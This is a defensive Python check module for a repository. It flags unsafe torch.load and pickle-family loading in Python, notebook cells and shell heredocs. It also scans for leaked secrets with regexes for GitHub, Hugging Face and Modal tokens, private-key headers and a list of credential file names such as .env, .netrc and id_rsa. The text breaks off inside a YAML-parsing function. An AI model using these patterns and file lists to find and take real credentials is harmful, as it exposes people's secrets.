"""Repository checks from the threat model (SECURITY.md, 27 December 2026).

- A checkpoint is read as tensors and plain data only: every torch.load passes weights_only=True, and no
  module imports a pickle-family loader, which can run code from the file it reads.
- No tracked file holds a credential of a service this repository uses (GitHub, Hugging Face, Modal) or a
  private key, no tracked file is a credential file, and the notebooks keep no outputs (Modal.ipynb's
  sign-in cell prints a link and a code).
- CI gives a pull request's code no secret and no write token.

Each check also runs on a planted case, so that a check which finds nothing is not taken for a clean
repository. A pattern finds only the formats below; GitHub's own secret scanning is a separate control.
Standard library only.
"""
import ast
import bisect
import codecs
import io
import itertools
import json
import os
import re
import subprocess
import sys
import tempfile
import tokenize
import unittest
from collections import Counter
from pathlib import Path

HERE = Path(__file__).resolve().parent
ROOT = HERE.parent
IGNORED = {".git", "build", "build-v1", "build-v2", "cache", "node_modules", "__pycache__"}  # the .gitignore folders


def tracked_files(root=ROOT):
    """The files git tracks under root; outside a git checkout of this repository, every file outside the
    ignored folders, so that the checks never pass by reading nothing."""
    try:
        out = subprocess.run(["git", "-C", str(root), "ls-files", "-z"], capture_output=True, check=True).stdout
        files = [root / n for n in out.decode("utf-8", "surrogateescape").split("\0") if n]
    except (OSError, subprocess.CalledProcessError):
        files = []
    if Path(__file__).resolve() not in {p.resolve() for p in files}:  # not this repository's checkout
        files = [p for p in root.rglob("*") if not IGNORED & set(p.relative_to(root).parts)]
    return sorted(p for p in files if p.is_file())


# The cell magics whose body IPython 9.0.0 hands to transform_cell, so that it runs as a cell of its own (E-10, E-16)
RUNS_BODY = {"capture", "time", "timeit"}
# The line magics that run their statement as Python in the notebook's namespace, each with its getopt options
# (IPython 9.0.0; %time's --no-raise-error is 9.19.0's); a %%timeit line's rest after its options is setup code, run
# before the body (the external facts of the break test of 6a9df8e, E-09, E-10; break test of 6a9df8e, H5)
RUNS_STATEMENT = {"time": "", "timeit": "n:r:tcp:qo", "prun": "D:l:rs:T:q"}


def magic_statement(line, first=False):
    """The Python IPython runs for a ! or % line: the statement of a %time, %timeit or %prun line after its options,
    and the setup code of a %%timeit line (first: the cell's first line), at the line's indent; "" for any other
    line, and None for an option or a statement this check cannot read."""
    m = re.match(r"([ \t]*)(%%?)(\w+)(.*)", line, re.S)
    if not m or m.group(3) not in RUNS_STATEMENT or m.group(2) == "%%" and not (first and m.group(3) == "timeit"):
        return ""
    indent, spec, words = m.group(1), RUNS_STATEMENT[m.group(3)], list(re.finditer(r"\S+", m.group(4)))
    k = int(m.group(3) == "time" and bool(words) and words[0].group() == "--no-raise-error")
    while m.group(3) != "time" and k < len(words) and words[k].group()[:1] == "-" and words[k].group() != "-":
        word, k = words[k].group(), k + 1
        if word == "--":
            break
        for at, c in enumerate(word[1:], 2):
            if c == ":" or c not in spec:  # IPython refuses an option it does not know (E-11)
                return None
            if spec[spec.index(c) + 1:][:1] == ":":
                k += at == len(word)  # the option's argument is the next word
                break
    statement = m.group(4)[words[k].start():].strip() if k < len(words) else ""
    if statement[:1] in ("%", "!"):  # read again: a magic in a magic, or a shell command (shell text already)
        return magic_statement(indent + statement) if statement[:1] == "%" else ""
    try:
        ast.parse(statement)
    except SyntaxError:
        return None
    return indent + statement


def notebook_cells(p, root=ROOT):
    """(name, python, shell, unread) for each code cell. IPython runs a ! line in a shell and a % line as a magic,
    and hands a cell that starts with a %% magic to that magic: a magic in RUNS_BODY runs its body as a cell, and so
    it is read as one; any other's text is read as shell text, and its body as Python when it parses. The rest of a
    cell is read as Python, with the Python each ! or % line runs (magic_statement). unread is a problem, or None:
    another magic whose body holds a loader call or a ! line, or does not parse, which this check cannot follow,
    or a line magic whose options or statement it cannot read. Blanked lines keep the line numbers."""
    name = p.relative_to(root).as_posix()
    for i, cell in enumerate(json.loads(p.read_text(encoding="utf-8"))["cells"]):
        if cell["cell_type"] != "code":
            continue
        lines = "".join(cell["source"]).split("\n")
        first = next((j for j, line in enumerate(lines) if line.strip()), 0)
        magic = (lines[first].lstrip()[2:].split() or [""])[0] if lines[first].lstrip().startswith("%%") else None
        if magic is not None and magic not in RUNS_BODY:
            body = "\n".join("" if j <= first else line for j, line in enumerate(lines))
            unread = LOADER_CALL.search(body) or any(line.lstrip().startswith("!") for line in body.split("\n"))
            unread = f"a %%{magic} cell with a loader call or a ! line in its body" if unread else None
            try:
                ast.parse(body)
            except SyntaxError:
                body, unread = "", unread or f"a %%{magic} cell whose body does not parse as Python"
            yield f"{name} cell {i}", body, "\n".join(lines), unread and f"{unread}, which this check cannot follow"
        else:
            python, shell, unread, j = list(lines), [""] * len(lines), None, 0
            while j < len(lines):
                k = j
                if lines[j].lstrip()[:1] in ("!", "%"):
                    # A ! or % line runs on over each line it ends with a backslash directly before the line end,
                    # which IPython 9.0.0 joins with one space (the external facts of the break test of 6a9df8e,
                    # E-12; break test of 6a9df8e, H9). The joined line is read on the first one's row.
                    while lines[k].endswith("\\") and k + 1 < len(lines):
                        k += 1
                    line = " ".join([part[:-1] for part in lines[j:k]] + [lines[k]])
                    statement = magic_statement(line, j == first)
                    if statement is None and unread is None:
                        unread = f"a {line.split()[0]} line whose options or statement this check cannot read"
                    python[j:k + 1] = [statement or ""] + [""] * (k - j)
                    shell[j:k + 1] = [line] + [""] * (k - j)
                j = k + 1
            yield f"{name} cell {i}", "\n".join(python), "\n".join(shell), unread


def shebang(p):
    """For a file without a suffix, "python" or "shell" when its first line is a #! line that names Python or a
    shell, else None: such a script runs as one too (break test of 6a9df8e, H19)."""
    if p.suffix:
        return None
    with open(p, "rb") as f:
        first = f.readline(256)
    if not first.startswith(b"#!"):
        return None
    if re.search(rb"\bpython[0-9.]*\b", first):
        return "python"
    return "shell" if re.search(rb"\b(?:sh|bash|dash|zsh|ksh)\b", first) else None


def python_sources(files, root=ROOT):
    """(name, source, where) for every Python file (by its suffix, or by shebang for one without a suffix), and for
    every notebook the Python of its code cells joined in order, since the cells share one namespace; where(line)
    names a notebook line's cell (None: name:line)."""
    for p in files:
        if p.suffix == ".py" or shebang(p) == "python":
            yield p.relative_to(root).as_posix(), p.read_text(encoding="utf-8"), None
        elif p.suffix == ".ipynb":
            cells = [(name, python) for name, python, _, _ in notebook_cells(p, root)]
            starts = list(itertools.accumulate([1] + [python.count("\n") + 1 for _, python in cells]))

            def where(n, cells=cells, starts=starts):
                k = bisect.bisect_right(starts, n) - 1
                return f"{cells[k][0]}:{n - starts[k] + 1}"
            yield p.relative_to(root).as_posix(), "\n".join(python for _, python in cells), where


SHELL_SUFFIXES = {".sh", ".bash", ".yml", ".yaml"}
# The lines of another file that a test runs through a shell, by how they start: test_bench_v2_review.py runs
# RESCORE.md's git add -f line with bash -c.
SHELL_LINES = {"model/RESCORE.md": "git add -f"}


def shell_sources(files, root=ROOT):
    """(name, text) for what runs through a shell: shell scripts, YAML files (the CI workflow's run steps), the
    lines SHELL_LINES names (each other line left blank) and each notebook cell's !, % and %% text. A file is read
    with its carriage returns, as bash reads it: to bash a CR is a character of the line, so "PY\r" ends no heredoc
    whose word is PY (break test of 6a9df8e, H6)."""
    for p in files:
        if p.suffix in SHELL_SUFFIXES or shebang(p) == "shell":
            yield p.relative_to(root).as_posix(), p.read_bytes().decode("utf-8")
        elif (name := p.relative_to(root).as_posix()) in SHELL_LINES:
            yield name, "\n".join(line if line.strip().startswith(SHELL_LINES[name]) else ""
                                  for line in p.read_text(encoding="utf-8").split("\n"))
        elif p.suffix == ".ipynb":
            for name, _, shell, _ in notebook_cells(p, root):
                yield name, shell


TORCH_LOADS = {("torch", "load"), ("torch", "serialization", "load")}
ALLOWLIST = {("torch", "serialization", "add_safe_globals"), ("torch", "serialization", "safe_globals")}
# Each loader that can run code from the file it reads, and the keyword whose literal value makes a call read data
# only (numpy.load and read_array read no pickle while allow_pickle is also left out, and not given by position: it is
# numpy.load's third parameter and read_array's second, the number after it); None where no keyword does.
# torch.distributed.checkpoint's load and load_state_dict unpickle the checkpoint's .metadata (break test of 6a9df8e,
# H23, seen with torch 2.8.0, as read_array's allow_pickle=True was with numpy 2.5.3).
LOADERS = {**dict.fromkeys(TORCH_LOADS | {("torch", "hub", "load_state_dict_from_url"),
                                         ("torch", "utils", "model_zoo", "load_url")}, ("weights_only", True)),
           ("numpy", "load"): ("allow_pickle", False, 2),
           ("numpy", "lib", "format", "read_array"): ("allow_pickle", False, 1), **dict.fromkeys([
               ("pandas", "read_pickle"), ("torch", "hub", "load"), ("torch", "jit", "load"),
               ("torch", "package", "PackageImporter"), ("torch", "serialization", "_load"),
               ("multiprocessing", "reduction", "ForkingPickler"), ("torch", "distributed", "checkpoint", "load"),
               ("torch", "distributed", "checkpoint", "load_state_dict"), *ALLOWLIST])}
PICKLE_FAMILY = {"pickle", "_pickle", "cPickle", "dill", "cloudpickle", "joblib", "shelve"}
MODULES = {key[:i] for key in LOADERS for i in range(1, len(key))}  # the modules a loader is reached through
DYNAMIC = {"__import__", "builtins.__import__", "importlib.import_module", "importlib.__import__", "sys.modules.get",
           "pkgutil.resolve_name"}  # resolve_name("torch:load") is torch.load (break test of 6a9df8e, H11)
LOADER_CALL = re.compile(r"\b(?:%s)\s*\(" % "|".join(sorted({key[-1] for key in LOADERS})))


def loader(dotted):
    """The LOADERS key that a dotted name ends in (a.torch.load counts: a may hold torch), or None."""
    parts = tuple(dotted.split("."))
    return next((key for key in LOADERS if parts[-len(key):] == key), None)


def dotted(node):
    """a.b.c for a chain of attribute lookups; a base that is not a name, such as a call's result, is left out."""
    parts = []
    while isinstance(node, ast.Attribute):
        parts.append(node.attr)
        node = node.value
    return ".".join(([node.id] if isinstance(node, ast.Name) else []) + parts[::-1])


def passes_weights_only(call):
    return any(k.arg == "weights_only" and isinstance(k.value, ast.Constant) and k.value.value is True
               for k in call.keywords)


def module_aliases(files, root=ROOT):
    """One alias table across the Python files: for each, by its module name and by its dotted path, each name an
    import there binds to a module in MODULES, so that from util import t, or util.t, in another module is read as
    that module (break test of 6a9df8e, H4)."""
    table = {}
    for p in files:
        if p.suffix != ".py":
            continue
        rel = p.relative_to(root).with_suffix("").parts
        for node in ast.walk(ast.parse(p.read_text(encoding="utf-8"), p.name)):
            if isinstance(node, ast.Import):
                pairs = [(a.asname or a.name.split(".")[0], a.name if a.asname else a.name.split(".")[0])
                         for a in node.names]
            elif isinstance(node, ast.ImportFrom) and node.module:
                pairs = [(a.asname or a.name, f"{node.module}.{a.name}") for a in node.names]
            else:
                continue
            for bound, real in pairs:
                if tuple(real.split(".")) in MODULES:
                    for module in {rel[-1], ".".join(rel)}:
                        table.setdefault(module, {}).setdefault(bound, set()).add(real)
    return table


def unsafe_loading(name, source, where=None, imported=None):
    """A torch.load used other than in a call that passes weights_only=True (a literal True), and so each loader in
    LOADERS (one with no keyword in any use); an import of a loader by name, which other modules could call
    unchecked; or an import of a pickle-family module. A name bound by several imports is read as each of them, and
    each loader it can name is checked by that loader's rule. A
    module in MODULES used as a value (not the base of a lookup, a call or an operand of a comparison) is a problem,
    as is a dynamic import, sys.modules lookup or pkgutil.resolve_name that names one or a pickle-family module, a
    getattr of a loader, a lookup in such a module's namespace (__dict__, __getattribute__) and a pickle-family module
    reached as its attribute. imported is module_aliases's table: a name another module binds to a module in MODULES
    is read as that module."""
    where = where or (lambda n: f"{name}:{n}")
    tree = ast.parse(source, name)
    alias, problems = {}, []
    for node in ast.walk(tree):
        if isinstance(node, ast.Import):
            for a in node.names:
                alias.setdefault(a.asname or a.name.split(".")[0], set()).add(
                    a.name if a.asname else a.name.split(".")[0])
        elif isinstance(node, ast.ImportFrom) and node.module:
            module = tuple(node.module.split("."))  # import * binds the module's loaders (load is in torch's __all__)
            star = [k[-1] for k in LOADERS if module[-len(k) + 1:] == k[:-1] and not k[-1].startswith("_")] or ["load"]
            for a in node.names:
                for bound, real in [(n, n) for n in star] if a.name == "*" else [(a.asname or a.name, a.name)]:
                    alias.setdefault(bound, set()).add(f"{node.module}.{real}")
                    if key := loader(f"{node.module}.{real}"):
                        what = "torch's load" if key in TORCH_LOADS else ".".join(key)
                        problems.append(f"{where(node.lineno)}: imports {what} by name, which other modules can call")
        if isinstance(node, (ast.Import, ast.ImportFrom)):
            modules = [a.name for a in node.names] if isinstance(node, ast.Import) else [node.module or ""]
            for m in modules:
                if m.split(".")[0] in PICKLE_FAMILY:
                    problems.append(f"{where(node.lineno)}: imports {m}, which can run code from the file it loads")

    def resolved(node):
        head, _, rest = dotted(node).partition(".")
        names = [".".join(filter(None, (target, rest))) for target in sorted(alias.get(head, set()) | {head})]
        return names + [".".join([real, *parts[i + 1:]]) for d in names for parts in [d.split(".")]
                        for i in range(1, len(parts))
                        for real in sorted((imported or {}).get(".".join(parts[:i]), {}).get(parts[i], ()))]

    def loads(node):
        """Every loader the node can name, each read by its own rule, so that one safe reading hides no other."""
        return list(dict.fromkeys(filter(None, map(loader, resolved(node)))))

    def unsafe(key, call=None):
        """What is unsafe in this use of a loader (a call, else any other use); None for a call that reads data only."""
        name, rule = "torch.load" if key in TORCH_LOADS else ".".join(key), LOADERS[key]
        if rule is None and key in ALLOWLIST:
            return f"{name}, which lets weights_only=True build more than tensors and plain data"
        if rule is None:
            return f"{name}, which can run code from the file it loads"
        if call is None:
            return f"{name} used other than in a call, so {rule[0]} goes unread"
        given = [k.value for k in call.keywords if k.arg == rule[0]]
        safe = (isinstance(given[0], ast.Constant) and given[0].value is rule[1] if given else rule[1] is False
                and len(call.args) <= rule[2] and all(k.arg for k in call.keywords)  # left out, and not set by **
                and not any(isinstance(a, ast.Starred) for a in call.args))  # or by a positional argument at its place
        return None if safe else f"{name} without {rule[0]}={rule[1]}"
    called = set()
    for node in ast.walk(tree):
        if isinstance(node, ast.Call) and isinstance(node.func, (ast.Name, ast.Attribute)) and loads(node.func):
            called.add(id(node.func))
            problems += [f"{where(node.lineno)}: {p}" for key in loads(node.func) for p in [unsafe(key, node)] if p]
    for node in ast.walk(tree):
        if isinstance(node, (ast.Name, ast.Attribute)) and id(node) not in called:
            problems += [f"{where(node.lineno)}: {unsafe(key)}" for key in loads(node)]
        # A string constant may be code that subprocess or exec runs, so each is read as shell text too. Only a
        # constant is: a string built at run time (joined with +, str.join or a format) is not read (break test of
        # 6a9df8e, H24; SECURITY.md, threat 5, says so).
        if isinstance(node, ast.Constant) and isinstance(node.value, (str, bytes)):
            text = node.value.decode("latin-1") if isinstance(node.value, bytes) else node.value
            problems += [f"{where(node.lineno)}: {p.split(': ', 1)[1]}" for p in unsafe_loading_in_shell("", text)]
    skip = {id(x) for n in ast.walk(tree) for x in ([n.value] if isinstance(n, ast.Attribute) else [n.func]
            if isinstance(n, ast.Call) else [n.left, *n.comparators] if isinstance(n, ast.Compare) else [])}
    for node in ast.walk(tree):
        if isinstance(node, (ast.Name, ast.Attribute)) and isinstance(node.ctx, ast.Load) and id(node) not in skip:
            module = next((m for d in resolved(node) for m in MODULES if tuple(d.split("."))[-len(m):] == m), None)
            if module:
                problems.append(f"{where(node.lineno)}: {'.'.join(module)} used as a value, so a load through it "
                                "goes unread")
        if isinstance(node, ast.Call) and DYNAMIC & set(resolved(node.func)) or isinstance(node, ast.Subscript) \
                and "sys.modules" in resolved(node.value):
            arg = node.slice if isinstance(node, ast.Subscript) else (node.args or [None])[0]
            if isinstance(arg, ast.Constant) and isinstance(arg.value, str) \
                    and re.split(r"[.:]", arg.value)[0] in {m[0] for m in MODULES} | PICKLE_FAMILY:
                problems.append(f"{where(node.lineno)}: imports {arg.value} dynamically, so a load through it goes unread")
        if isinstance(node, ast.Attribute) and node.attr in PICKLE_FAMILY | {"__dict__", "__getattribute__"}:
            base = next((".".join(m) for d in resolved(node.value) for m in MODULES
                         if tuple(d.split("."))[-len(m):] == m), None)  # torch.serialization.pickle is pickle
            if base and node.attr in PICKLE_FAMILY:
                problems.append(f"{where(node.lineno)}: {base}.{node.attr}, a pickle-family module, which can run code "
                                "from the file it loads")
            elif base:
                problems.append(f"{where(node.lineno)}: {base}.{node.attr} looks a name up in {base}, so a load "
                                "through it goes unread")
        if isinstance(node, ast.Call) and {"getattr", "builtins.getattr"} & set(resolved(node.func)) \
                and len(node.args) > 1 and isinstance(node.args[1], ast.Constant) and isinstance(node.args[1].value, str):
            keys = dict.fromkeys(filter(None, (loader(f"{d}.{node.args[1].value}") for d in resolved(node.args[0]))))
            problems += [f"{where(node.lineno)}: {unsafe(key)}" for key in keys]
    return problems


SHELL_LOAD = re.compile(r"\btorch\s*\.\s*(?:serialization\s*\.\s*)?load\s*\(")
# A heredoc's operator and word, as bash reads them: the word runs to a blank or a metacharacter, and parts of it
# may be quoted. Its body is found by the code that uses this, as bash finds it.
HEREDOC = re.compile(r"(?<!<)<<(-?)(?!<)[ \t]*((?:[^\s<>|&;()'\"\\]|\\.|'[^'\n]*'|\"[^\"\n]*\")+)[^\n]*\n")
SHELL_PICKLE = re.compile(r"\b(?:from\s+|import\s+(?:[\w.]+(?:\s+as\s+\w+)?\s*,\s*)*)(%s)\b"
                          % "|".join(sorted(PICKLE_FAMILY)))
# A shell expansion, as far as this check reads one: ${...}, $(...) with one level of parentheses inside, `...`, a
# variable (bash reads every word character after the $ as its name) or a special parameter.
EXPANSION = r"\$\{[^}\n]*\}|\$\((?:[^()\n]|\([^()\n]*\))*\)|`[^`\n]*`|\$\w+(?!\w)|\$[@*#?$!-]"
# A name with an expansion in or before it, which no reading of the text can know: ${T}.load(, tor${X}ch.load(,
# $(echo torch).load(, import pic${X}kle (break test of 6a9df8e, H7). A from is an import only with the import after
# its name, as Python reads it, so prose such as "copies from `raw`" in a docstring is none.
EXPANDED_LOAD = re.compile(rf"(?:\w|{EXPANSION})*(?:{EXPANSION})(?:\w|{EXPANSION})*"
                           r"\s*\.\s*(?:serialization\s*\.\s*)?load\s*\(")
EXPANDED_IMPORT = re.compile(rf"\bimport\s+(?:[\w.]+(?:\s+as\s+\w+)?\s*,\s*)*[\w.]*(?:{EXPANSION})"
                             rf"|\bfrom\s+[\w.]*(?:{EXPANSION})(?:[\w.]|{EXPANSION})*\s+import\b")


def call_passes_weights_only(text):
    """Whether the call that text starts with passes weights_only=True. Python's tokenizer finds where the call
    ends, so a bracket, comment or string is not taken for an argument, and the call is then parsed; None for a
    call that either step cannot read, and for one whose text holds a $ or a backtick: the shell may expand it into
    anything, even inside a Python comment, such as a newline and a ) that end the call before weights_only=True
    (break test of 6a9df8e, H15)."""
    depth = 0
    try:
        for token in tokenize.generate_tokens(io.StringIO(text).readline):
            if token.type == tokenize.OP and token.string in "([{":
                depth += 1
            elif token.type == tokenize.OP and token.string in ")]}":
                depth -= 1
                if depth == 0:
                    lines = text.split("\n")[:token.end[0]]
                    lines[-1] = lines[-1][:token.end[1]]
                    if re.search(r"[$`]", "\n".join(lines)):
                        return None
                    call = ast.parse("\n".join(lines), mode="eval").body
                    return isinstance(call, ast.Call) and passes_weights_only(call)
    except (tokenize.TokenError, SyntaxError):
        return None
    return None


def bash_body(body):
    """An unquoted heredoc body as bash hands it on: a backslash before \\, $ or ` goes, and a backslash-newline
    joins two lines. A joined line keeps the number of its first line: the newlines it lost come after it."""
    marked = re.sub(r"\\([\\$`\n])", lambda c: "\0" if c.group(1) == "\n" else c.group(1), body)
    return "\n".join(line.replace("\0", "") + "\n" * line.count("\0") for line in marked.split("\n"))


def unsafe_loading_in_shell(name, text):
    """Python inside shell text. Each heredoc is read as bash reads it: its delimiter is its word without quotes,
    its body ends at a line that is exactly the delimiter (after leading tabs, for <<-) or at the end, and an
    unquoted body is read as bash_body says. Every << is tried, so one that is not a heredoc hides none. A body
    that parses as Python is checked as Python, and one that does not, on a line that names python, is a problem.
    All of the text, and each body bash changes, is also searched by name for calls of torch.load and
    torch.serialization.load, each call read by call_passes_weights_only, and for imports of a pickle-family
    module, and so is the text as the shell joins its words and, at a \\-newline (quoted or not), its lines. A problem
    two readings find on one line counts once. A name is matched across readings by where it starts in the text."""
    parsed, texts = Counter(), [(0, text)]

    def cut(part, at, pattern):
        """part without what pattern matches (but its group 1, when that matched), and the offset in text of each
        character left."""
        out, left, last = [], [], 0
        for c in re.finditer(pattern, part):
            keep = c.span(1) if c.lastindex else (c.end(), c.end())
            out += [part[last:c.start()], part[keep[0]:keep[1]]]
            left += at[last:c.start()] + at[keep[0]:keep[1]]
            last = c.end()
        return "".join(out + [part[last:]]), left + at[last:]
    readings = [(text, list(range(len(text))))]  # each text a name is read in, and where its characters are in text
    for m in filter(None, (HEREDOC.match(text, at.start()) for at in re.finditer("<<", text))):
        delimiter = "".join("".join(part) for part in re.findall(r"\\(.)|'([^']*)'|\"([^\"]*)\"|(.)", m.group(2)))
        lines = [line.lstrip("\t") if m.group(1) else line for line in text[m.end():].split("\n")]
        body = "\n".join(lines[:lines.index(delimiter) if delimiter in lines else len(lines)]) + "\n"
        first = text.count("\n", 0, m.end())
        if not re.search(r"['\"\\]", m.group(2)) and bash_body(body) != body:
            at, o = [], m.end()
            for line in text[m.end():].split("\n")[:body.count("\n")]:
                at += range(o + (len(line) - len(line.lstrip("\t")) if m.group(1) else 0), o + len(line) + 1)
                o += len(line) + 1
            readings.append(cut(body, at, r"\\([\\$`])|\\\n"))  # as bash_body reads it; its moving of the newlines
            body = bash_body(body)                               # a \-newline lost changes no name's start
            texts.append((first, body))
        try:
            parsed |= Counter(unsafe_loading(name, body, lambda n, first=first: f"{name}:{n + first}"))
        except SyntaxError:
            if re.search(r"\bpython", text[text.rfind("\n", 0, m.start()) + 1:m.end()]):
                parsed[f"{name}:{first}: a Python heredoc this check cannot read"] = 1
    named = Counter()
    for first, part in texts:
        named |= Counter([f"{name}:{first + part.count(chr(10), 0, m.start()) + 1}: "
                          + ("torch.load without weights_only=True" if ok is False
                             else "a torch.load call this check cannot read")
                          for m in SHELL_LOAD.finditer(part) for ok in [call_passes_weights_only(part[m.start():])]
                          if not ok]
                         + [f"{name}:{first + part.count(chr(10), 0, m.start()) + 1}: imports {m.group(1)}, "
                            "which can run code from the file it loads" for m in SHELL_PICKLE.finditer(part)])

    def places(part, at):
        """Each name in part: where in text it starts, and what it is."""
        return ({(at[m.start()], "torch.load") for m in SHELL_LOAD.finditer(part)}
                | {(at[m.start()], f"imports {m.group(1)}") for m in SHELL_PICKLE.finditer(part)})

    def continued(part):
        """part without its \\-newlines, as the shell joins lines, and the row of part that an offset in it is on."""
        cuts = [m.start() - 2 * i for i, m in enumerate(re.finditer(r"\\\n", part))]
        part = part.replace("\\\n", "")
        return part, lambda at: part.count("\n", 0, at) + 1 + bisect.bisect_right(cuts, at)
    # A name the shell joins (the text without quotes, backslashes and \-newlines, each name on the row it starts on)
    # that neither the text as written nor a heredoc body bash changes holds where it starts, and an expansion inside
    # a torch.load name, are names this check cannot read. A whole name that the shell merges into a longer word
    # (my'"torch.load) starts where no joined name does, so it cancels none (break test of 6a9df8e, H10).
    bare = cut(*cut(text, readings[0][1], r"\$(?=['\"])|['\"]|\\(?=[^\n])"), r"\\\n")
    joined = places(*bare)
    split = Counter((text.count("\n", 0, at) + 1, what)
                    for at, what in joined - {p for part, at in readings for p in places(part, at)})
    part, row = continued(text)
    split.update((row(m.start()), "torch.load")
                 for m in re.finditer(r"\btorch\s*\.\s*(?:serialization\s*\.\s*)?[\w'\"\\]*\$", part))
    expanded = {(text.count("\n", 0, bare[1][m.start()]) + 1, what) for pattern, what in
                ((EXPANDED_LOAD, "torch.load"), (EXPANDED_IMPORT, "an import")) for m in pattern.finditer(bare[0])}
    split.update(expanded - set(split))
    named.update(f"{name}:{row}: {what} split by shell quoting or expansion, which this check cannot read"
                 for (row, what), n in split.items() for _ in range(n))
    # bash decodes the escapes of a $'...' string (\x61, \141 and \u0061 are each a), which no reading here does, so
    # such a string with a backslash in it is text this check cannot read (break test of 6a9df8e, H8).
    named.update(f"{name}:{text.count(chr(10), 0, m.start()) + 1}: a $'...' string with an escape, which this check "
                 "cannot read" for m in re.finditer(r"\$'[^'\\]*\\", text))
    return list((parsed | named).elements())


def loading_problems(files, root=ROOT):
    """Every unsafe load in these files: Python is parsed, shell text is read as unsafe_loading_in_shell says. A
    problem that a notebook's Python and its shell text both find counts once. YAML is read as written, so a YAML
    form that yaml_without_comments does not follow (such as an escape, which YAML decodes before the shell runs
    the text) is a problem too."""
    imported = module_aliases(files, root)
    python = [p for name, src, where in python_sources(files, root) for p in unsafe_loading(name, src, where, imported)]
    shell = [p for name, text in shell_sources(files, root) for p in unsafe_loading_in_shell(name, text)]
    yaml = [f"{p.relative_to(root).as_posix()}:{row}: YAML this check cannot read ({what})"
            for p in files if p.suffix in (".yml", ".yaml")
            for row, what in dict.fromkeys(yaml_without_comments(p.read_text(encoding="utf-8"))[2])]
    magic = [f"{name}: {unread}" for p in files if p.suffix == ".ipynb"
             for name, _, _, unread in notebook_cells(p, root) if unread]
    return list((Counter(python) | Counter(shell)).elements()) + yaml + magic


CREDENTIALS = {
    # The token prefixes GitHub lists in "About authentication to GitHub" (docs.github.com, read 27 December 2026).
    "GitHub token": re.compile(r"(?<![A-Za-z0-9])(?:gh[pousr]_[A-Za-z0-9_]{30,}|github_pat_[A-Za-z0-9_]{30,})"),
    # huggingface_hub 0.36.0 tells a token by token.startswith("hf_"); the length bound is ours, to pass
    # names such as hf_transfer.
    "Hugging Face token": re.compile(r"(?<![A-Za-z0-9])hf_[A-Za-z0-9]{30,}"),
    # modal 1.7.1 (modal/config.py): token_id = "ak-...", token_secret = "as-..." in .modal.toml.
    "Modal token": re.compile(r"(?<![A-Za-z0-9])a[ks]-[A-Za-z0-9]{20,}"),
    # PEM and OpenSSH keys; OpenPGP's armor header (RFC 9580 and RFC 4880, where PGP 2.x writes SECRET) and a
    # PuTTY key file's first line, versions 2 and 3 (the external facts of the break test of 6a9df8e, E-14, E-15,
    # E-18; break test of 6a9df8e, H14).
    "private key": re.compile(r"-----BEGIN (?:[A-Z0-9 ]*PRIVATE KEY|PGP (?:PRIVATE|SECRET) KEY BLOCK)-----"
                              r"|PuTTY-User-Key-File-\d+:"),
}
CREDENTIAL_FILES = {".modal.toml",  # Modal's token file (modal 1.7.1, modal/config.py)
                    "token", "stored_tokens",  # huggingface_hub 0.36.0: HF_TOKEN_PATH and HF_STORED_TOKENS_PATH
                    ".env", ".netrc", ".git-credentials",
                    # OpenSSH's default identity files (ssh(1) and ssh-keygen(1), E-12, E-13), and id_dsa, one in
                    # OpenBSD 7.4 (E-19)
                    "id_mldsa44_ed25519", "id_mldsa87_p384", "id_ecdsa384_sk", "id_ecdsa_sk", "id_ecdsa",
                    "id_ed25519_sk", "id_ed25519", "id_rsa", "id_dsa"}


def file_text(path):
    """A file's text, decoded by its byte order mark (UTF-8, 16 or 32), else as UTF-8 with replacements. A file with
    no mark that holds a NUL byte, as UTF-16 or 32 text does, is also read as UTF-16 and 32 in each byte order, each
    reading after the one before on a line of its own, so a later reading's lines count on from there (break test
    of 6a9df8e, H21)."""
    data = path.read_bytes()
    for bom, encoding in ((codecs.BOM_UTF32_LE, "utf-32"), (codecs.BOM_UTF32_BE, "utf-32"), (codecs.BOM_UTF8, "utf-8-sig"),
                          (codecs.BOM_UTF16_LE, "utf-16"), (codecs.BOM_UTF16_BE, "utf-16")):
        if data.startswith(bom):
            return data.decode(encoding, "replace")
    encodings = ("utf-8", "utf-16-le", "utf-16-be", "utf-32-le", "utf-32-be") if b"\0" in data else ("utf-8",)
    return "\n".join(data.decode(encoding, "replace") for encoding in encodings)


def credentials(name, text):
    """Where text holds a credential-looking string, after a character other than a letter or digit (so a token
    right after _ counts); only its kind and line, never the string."""
    return [f"{name}:{text.count(chr(10), 0, m.start()) + 1}: {kind}"
            for kind, pattern in CREDENTIALS.items() for m in pattern.finditer(text)]


def credential_file(path):
    return path.name in CREDENTIAL_FILES or path.suffix.lower() == ".pem"  # KEY.PEM too (break test of 6a9df8e, H21)


def notebook_outputs(name, text):
    cells = json.loads(text)["cells"]
    return [f"{name} cell {i}: saved output" for i, c in enumerate(cells) if c["cell_type"] == "code" and c.get("outputs")]


PERMISSIONS = re.compile(r"""(?:^|(?<=[\s{,]))(["']?)permissions\1[ \t]*:""", re.M)
READ_ONLY = {"read", "none", "read-all"}
USES = re.compile(r"""(?<![\w-])(["']?)uses\1[ \t]*:""")
SHELL = re.compile(r"""(?<![\w-])(["']?)shell\1[ \t]*:""")
ACTION = re.compile(r"[\w.-]+/[\w.-]+(?:/[^\s@]+)?@[\w./-]+|\./\S*|docker://\S+")
PROPERTIES = r"(?:[&!]\S*\s+)*"  # an anchor or a tag before a node
BLOCK_SCALAR = re.compile(rf"(?:(?:^|\s)-|:)\s+{PROPERTIES}[|>][1-9+-]{{0,2}}$|^\s*{PROPERTIES}[|>][1-9+-]{{0,2}}$")
SPACE = ("", " ", "\t")


def yaml_without_comments(text, decoded=False):
    """(text, structure, unreadable) for a workflow. text has its comments removed: a # starts one only outside
    quotes and outside a block scalar; with decoded, each '' inside a single-quoted scalar is the one ' YAML reads
    there. structure is text with the part of a line inside a multi-line quoted scalar,
    and each line of a block scalar, blanked, so that only keys are read there. A quote starts a scalar only where
    a node starts (a line's start; after a ": ", "- " or "? "; in a flow collection after its bracket or a comma);
    elsewhere it is a plain scalar's text, as YAML reads it. A quoted scalar is followed across lines; a block
    scalar (| or > ending a line) runs while lines are blank or indented deeper than its key. unreadable is
    (line, what) for each form this reader does not follow."""
    kept_lines, structure, unreadable = [], [], []
    quote, block, flow, node, plain, deeper = None, None, 0, True, False, None
    for row, line in enumerate(text.split("\n"), 1):
        if re.search("[\x85\u2028\u2029]", line):  # which YAML version GitHub reads is not established (U-6)
            unreadable.append((row, "U+0085, U+2028 or U+2029, a line break in YAML 1.1"))
        indent = len(line) - len(line.lstrip())
        if block is not None:
            if not line.strip() or indent > block:
                kept_lines.append(line)
                structure.append("")
                continue
            block = None
